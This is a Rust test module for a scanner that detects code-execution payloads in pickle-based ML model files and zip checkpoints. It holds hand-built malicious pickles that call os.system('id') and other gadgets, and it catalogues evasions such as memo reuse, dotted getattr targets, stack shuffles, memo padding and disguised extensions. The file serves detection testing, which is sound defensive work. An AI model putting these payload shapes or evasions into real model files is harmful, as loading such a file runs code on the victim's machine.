            ("importlib", "import_module"),
        ] {
            assert!(rce_detected("m.pkl", &pickle_p0(m, n)), "protocol 0 {m}.{n}");
            assert!(rce_detected("m.pkl", &pickle_p4(m, n)), "protocol 4 {m}.{n}");
        }
    }

    #[test]
    fn pickle_module_reused_from_memo_is_resolved() {
        // `os` is pushed once, then fetched back from the memo for the second import.
        let mut p = vec![0x80, 0x04];
        short_str(&mut p, "os"); // memo 0
        short_str(&mut p, "getcwd"); // memo 1
        p.push(0x93);
        p.push(0x94); // memo 2
        p.extend_from_slice(b")R0"); // call getcwd(), drop the result
        p.extend_from_slice(b"h\x00"); // BINGET 0 -> "os"
        short_str(&mut p, "system");
        p.push(0x93);
        short_str(&mut p, "id");
        p.extend_from_slice(b"\x85R.");
        assert!(rce_detected("m.pkl", &p));
    }

    #[test]
    fn pickle_is_found_by_content_whatever_the_file_is_called() {
        let p = pickle_p4("os", "system");
        for name in ["weights.safetensors", "notes.txt", "no_extension", "data.json"] {
            assert!(rce_detected(name, &p), "{name}");
        }
    }

    #[test]
    fn evasions_that_reach_code_through_benign_looking_shapes_are_detected() {
        // Legacy torch.save: several pickles back to back; the payload is in the second.
        let mut legacy = b"\x80\x02K\x05.".to_vec();
        legacy.extend_from_slice(&pickle_p4("os", "system"));
        assert!(rce_detected("old.pt", &legacy), "second pickle of a legacy file");
        // Dotted names are resolved with getattr: benign module, dangerous target.
        assert!(rce_detected("m.pkl", &pickle_p4("collections", "_sys.getrecursionlimit")));
        assert!(rce_detected("m.pkl", &pickle_p4("torch", "serialization.os.system")));
        // INST imports like GLOBAL.
        assert!(rce_detected("m.pkl", b"(Vid\nios\nsystem\n."));
        // The import runs before the parse error.
        assert!(rce_detected("m.pkl", b"cos\nsystem\n(S'id'\ntR\xff\xff"));
        // Module name pushed as a non-literal value: computed at load time.
        let mut dynamic = vec![0x80, 0x04];
        short_str(&mut dynamic, "os");
        dynamic.extend_from_slice(b")\x93.");
        assert!(rce_detected("m.pkl", &dynamic));
        // Python 2 spellings.
        assert!(rce_detected("m.pkl", &pickle_p0("commands", "getoutput")));
        assert!(rce_detected("m.pkl", &pickle_p0("__builtin__", "apply")));
    }

    #[test]
    fn stack_shuffles_before_stack_global_do_not_hide_the_import() {
        // os, system, x; POP; STACK_GLOBAL; 'id'; TUPLE1; REDUCE; then an invalid byte.
        let pop = b"\x80\x04\x8c\x02os\x8c\x06system\x8c\x01x0\x93\x8c\x02id\x85R\xff";
        // DUP then POP, and MARK ... POP_MARK, between the operands and STACK_GLOBAL.
        let dup = b"\x80\x04\x8c\x02os\x8c\x06system20\x93\x8c\x02id\x85R\xff";
        let pop_mark = b"\x80\x04\x8c\x02os\x8c\x06system(\x8c\x01a\x8c\x01b1\x93\x8c\x02id\x85R\xff";
        for (what, p) in [("POP", &pop[..]), ("DUP", &dup[..]), ("POP_MARK", &pop_mark[..])] {
            for name in ["model.pt", "x.bin", "x.pkl"] {
                assert!(rce_detected(name, p), "{what} {name}");
            }
        }
    }

    #[test]
    fn computed_import_is_dangerous_even_in_a_broken_stream() {
        let mut p = vec![0x80, 0x04];
        short_str(&mut p, "os");
        p.extend_from_slice(b")\x93)R\xff");
        assert!(rce_detected("x.bin", &p));
        // A non-pickle file under a model extension is not judged as a pickle.
        assert!(!rce_detected("x.bin", b"\x93\x93\x93 not a pickle"));
    }

    #[test]
    fn known_gadgets_outside_os_and_builtins_are_detected() {
        for (m, n) in [
            ("pydoc", "pipepager"),
            ("_osx_support", "_read_output"),
            ("numpy.testing._private.utils", "runstring"),
            ("uuid", "_get_command_stdout"),
            ("operator", "methodcaller"),
            ("operator", "attrgetter"),
        ] {
            assert!(rce_detected("m.pkl", &pickle_p0(m, n)), "protocol 0 {m}.{n}");
            assert!(rce_detected("m.pkl", &pickle_p4(m, n)), "protocol 4 {m}.{n}");
        }
    }

    /// BINGET of a 4-byte memo index (LONG_BINGET).
    fn long_get(out: &mut Vec<u8>, idx: u32) {
        out.push(b'j');
        out.extend_from_slice(&idx.to_le_bytes());
    }

    #[test]
    fn large_benign_pickle_reusing_memoized_module_names_is_clean() {
        // What CPython writes for [{"k0": 0, ...300k keys}, OrderedDict(), Counter()]:
        // every key is memoized, and `collections` is fetched back from the memo.
        let mut p = vec![0x80, 0x04, b']', 0x94, b'(', b'}', 0x94, b'('];
        let mut memo = 2u32;
        for i in 0..300_000u32 {
            short_str(&mut p, &format!("k{i}"));
            memo += 1;
            p.extend_from_slice(b"J");
            p.extend_from_slice(&i.to_le_bytes());
        }
        p.push(b'u');
        let collections = memo;
        short_str(&mut p, "collections");
        short_str(&mut p, "OrderedDict");
        p.extend_from_slice(b"\x93\x94)R\x94");
        long_get(&mut p, collections);
        short_str(&mut p, "Counter");
        p.extend_from_slice(b"\x93\x94)R\x94e.");
        let dets = SbkScanner::new().scan_bytes(Path::new("vocab.pkl"), &p);
        assert!(dets.is_empty(), "{dets:?}");
    }

    #[test]
    fn padding_the_memo_past_its_cap_does_not_hide_imports() {
        let mut pad = vec![0x80, 0x04];
        short_str(&mut pad, "pad");
        pad.extend(std::iter::repeat_n(0x94, (1 << 20) + 16));
        // A literal import after the padding is still judged.
        let mut literal = pad.clone();
        short_str(&mut literal, "os");
        short_str(&mut literal, "system");
        literal.extend_from_slice(b"\x93.");
        let dets = SbkScanner::new().scan_bytes(Path::new("m.pkl"), &literal);
        assert!(dets.iter().any(|d| d.rule_id == "SBK-AI-MODEL-RCE" && d.level == ThreatLevel::Critical), "{dets:?}");
        // An operand fetched from past the cap is unknown: reported, but not as Critical.
        let mut unknown = pad;
        long_get(&mut unknown, (1 << 20) + 8);
        short_str(&mut unknown, "system");
        unknown.extend_from_slice(b"\x93.");
        let dets = SbkScanner::new().scan_bytes(Path::new("m.pkl"), &unknown);
        assert!(dets.iter().any(|d| d.rule_id == "SBK-AI-MODEL-UNINSPECTED" && d.level == ThreatLevel::Medium), "{dets:?}");
        assert!(!dets.iter().any(|d| d.level == ThreatLevel::Critical), "{dets:?}");
    }

    #[test]
    fn benign_pickle_under_a_non_pickle_extension_is_reported_as_disguised() {
        let mut p = vec![0x80, 0x04];
        short_str(&mut p, "collections");
        short_str(&mut p, "OrderedDict");
        p.extend_from_slice(b"\x93)R.");
        let dets = SbkScanner::new().scan_bytes(Path::new("weights.safetensors"), &p);
        assert!(dets.iter().any(|d| d.rule_id == "SBK-AI-MODEL-DISGUISED" && d.level == ThreatLevel::High));
        // Extensionless files (Hugging Face blobs) and real pickles are not "disguised".
        assert!(SbkScanner::new().scan_bytes(Path::new("blob"), &p).is_empty());
        assert!(SbkScanner::new().scan_bytes(Path::new("model.pkl"), &p).is_empty());
        // A real safetensors header can start with 80 02..05; it is not a pickle.
        let mut st = 0x280u64.to_le_bytes().to_vec();
        st.extend_from_slice(b"{\"__metadata__\":{\"format\":\"pt\"}}");
        assert!(SbkScanner::new().scan_bytes(Path::new("model.safetensors"), &st).is_empty());
    }

    #[test]
    fn random_pickle_bodies_never_panic() {
        let scanner = SbkScanner::new();
        let mut seed: u64 = 0x9E37_79B9_7F4A_7C15;
        for _ in 0..3000 {
            let mut buf = vec![0x80, 0x04];
            let len = (seed >> 58) as usize + 1;
            for _ in 0..len {
                seed = seed.wrapping_mul(6364136223846793005).wrapping_add(1442695040888963407);
                buf.push((seed >> 56) as u8);
            }
            let _ = scan_pickle_model_bytes(Path::new("f.pkl"), &buf, "x");
            let _ = scanner.scan_bytes(Path::new("f"), &buf);
        }
    }

    #[test]
    fn ordinary_model_pickles_are_not_flagged() {
        // What torch.save / numpy / sklearn-style checkpoints import.
        let mut p = vec![0x80, 0x04];
        for (m, n) in [
            ("collections", "OrderedDict"),
            ("torch._utils", "_rebuild_tensor_v2"),
            ("numpy._core.multiarray", "_reconstruct"),
            ("sklearn.ensemble._forest", "RandomForestRegressor"),
            ("builtins", "slice"),
        ] {
            short_str(&mut p, m);
            short_str(&mut p, n);
            p.push(0x93);
            p.push(b'0'); // POP
        }
        p.push(b'.');
        assert!(!rce_detected("model.pt", &p));
        assert!(!rce_detected("model.pkl", &p));
        // Arbitrary binaries that only happen to use a model extension.
        assert!(!rce_detected("blob.bin", b"\x7fELF\x02\x01\x01 not a pickle at all"));
    }

    use crate::fixtures::{stored_zip, EVIL_PICKLE};

    #[test]
    fn large_files_get_hash_and_model_checks() {
        let dir = std::env::temp_dir().join(format!("usn_sbk_large_{}", std::process::id()));
        let _ = fs::remove_dir_all(&dir);
        fs::create_dir_all(&dir).unwrap();
        let pad = vec![0u8; 17 * 1024 * 1024];

        // A torch-style archive over 16 MiB whose pickle is the LAST entry (found via the central directory).
        fs::write(dir.join("model.pt"), stored_zip(&[("archive/data/0", &pad), ("archive/data.pkl", EVIL_PICKLE)])).unwrap();
        // The same archive with a harmless pickle must stay clean.
        let ok = b"\x80\x02}q\x00X\x01\x00\x00\x00aK\x01s.";
        fs::write(dir.join("clean.pt"), stored_zip(&[("archive/data/0", &pad), ("archive/data.pkl", ok)])).unwrap();
        // A legacy pickle over 16 MiB: the import comes first, then a big bytes payload.
        let mut legacy = b"\x80\x04cposix\nsystem\nq\x00B".to_vec();
        legacy.extend_from_slice(&(pad.len() as u32).to_le_bytes());
        legacy.extend_from_slice(&pad);
        legacy.extend_from_slice(b"\x85R.");
        fs::write(dir.join("legacy.pkl"), &legacy).unwrap();
        // A known-bad model file (`.bin`) over 16 MiB matched by hash.
        let mut known = pad.clone();
        known.extend_from_slice(b"known bad");
        fs::write(dir.join("known.bin"), &known).unwrap();
        // Big text: content not inspected, and the report counts it.
        fs::write(dir.join("big.log"), vec![b'x'; 17 * 1024 * 1024]).unwrap();

        let mut sc = SbkScanner::new();
        sc.add_malicious_hash(blake3_hex(&known));
        let hit = |name: &str, rule: &str| sc.scan_file(&dir.join(name)).iter().any(|d| d.rule_id == rule);
        assert!(hit("model.pt", "SBK-AI-MODEL-RCE-ZIP"));
        assert!(sc.scan_file(&dir.join("clean.pt")).is_empty());
        assert!(hit("legacy.pkl", "SBK-AI-MODEL-RCE"));
        assert!(hit("known.bin", "SBK-HASH-MATCH"));

        let report = sc.scan_directory(&dir, 2);
        assert!(report.detections.iter().any(|d| d.rule_id == "SBK-AI-MODEL-RCE-ZIP"));
        assert!(report.detections.iter().any(|d| d.rule_id == "SBK-HASH-MATCH"));
        // Text patterns and YARA did not run on any of the five large files.
        assert_eq!(report.content_skipped, 5, "{report:?}");

        let db = UsnDatabase::open_in_memory().unwrap();
        let r = sc.scan_directory_with_db(&dir, 2, &db);
        assert!(r.detections.iter().any(|d| d.rule_id == "SBK-AI-MODEL-RCE-ZIP" && d.blake3.is_some()));
        assert_eq!(r.content_skipped, 5);
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn malformed_zip_directories_never_panic() {
        let path = std::env::temp_dir().join(format!("usn_sbk_zipfuzz_{}.pt", std::process::id()));
        let good = stored_zip(&[("archive/data.pkl", EVIL_PICKLE)]);
        let mut seed = 0x9E37_79B9_7F4A_7C15u64;
        for _ in 0..400 {
            let mut z = good.clone();
            // Corrupt a few bytes, often inside the central directory and EOCD.
            for _ in 0..4 {
                seed ^= seed << 13;
                seed ^= seed >> 7;
                seed ^= seed << 17;
                let i = (seed as usize) % z.len();
                z[i] = (seed >> 32) as u8;
            }
            seed ^= seed << 13;
            z.truncate(z.len() - (seed as usize % 8));
            fs::write(&path, &z).unwrap();
            let mut f = fs::File::open(&path).unwrap();
            let _ = zip_pkl_entries_from_file(&mut f, z.len() as u64, 1024);
        }
        let _ = fs::remove_file(&path);
    }

    #[test]
    fn zip64_streamed_pickle_is_found_through_the_central_directory() {
        // Written by Python `zipfile` with force_zip64 and streaming: the local headers carry
        // no sizes (data descriptor), so only the central directory locates the pickle.
        let hex = [
            "504b03042d00000008000000210036638d75ffffffffffffffff0e001400617263686976652f646174612f3001001000",
            "400000000000000006000000000000006360a00c0000504b03042d000000080000002100159716b9ffffffffffffffff",
            "10001400617263686976652f646174612e706b6c010010002b000000000000002d000000000000006b604a2ec82fceac",
            "e02aae2c2e49cde52a648810646060482e2dca51482dcbccd12b492d2ea929ce680dd20300504b01022d032d00000008",
            "000000210036638d7506000000400000000e0000000000000000000000800100000000617263686976652f646174612f",
            "30504b01022d032d000000080000002100159716b92d0000002b00000010000000000000000000000080014600000061",
            "7263686976652f646174612e706b6c504b050600000000020002007a000000b50000000000",
        ]
        .concat();
        let zip: Vec<u8> = (0..hex.len()).step_by(2).map(|i| u8::from_str_radix(&hex[i..i + 2], 16).unwrap()).collect();
        assert_eq!(zip.len(), 325);
        let dets = SbkScanner::new().scan_bytes(Path::new("model.pt"), &zip);
        assert!(dets.iter().any(|d| d.rule_id == "SBK-AI-MODEL-RCE-ZIP"), "{dets:?}");
    }

    #[test]
    fn zip_pickle_reads_have_a_total_budget() {
        // One 1 MiB stored pickle entry, plus 200 extra directory records pointing at it.
        let mut z = stored_zip(&[("a.pkl", &vec![b'.'; 1024 * 1024])]);
        let eocd = z.len() - 22;
        let cd_off = u32::from_le_bytes(z[eocd + 16..eocd + 20].try_into().unwrap()) as usize;
        let record = z[cd_off..eocd].to_vec();
        let mut cd = record.clone();
        for _ in 0..200 {
            cd.extend_from_slice(&record);
        }
        let mut tail = z.split_off(eocd);
        z.truncate(cd_off);
        z.extend_from_slice(&cd);
        tail[8..10].copy_from_slice(&201u16.to_le_bytes());
        tail[10..12].copy_from_slice(&201u16.to_le_bytes());
        tail[12..16].copy_from_slice(&(cd.len() as u32).to_le_bytes());
        z.extend_from_slice(&tail);

        let budget = 4 * 1024 * 1024;
        let entries = zip_pkl_entries_from_file(&mut std::io::Cursor::new(&z), z.len() as u64, budget);
        let total: usize = entries.iter().map(|(_, d, _)| d.len()).sum();
        assert!(total <= budget, "read {total} bytes");
        // The repeated offset is read once.
        assert_eq!(entries.len(), 1);
    }
}
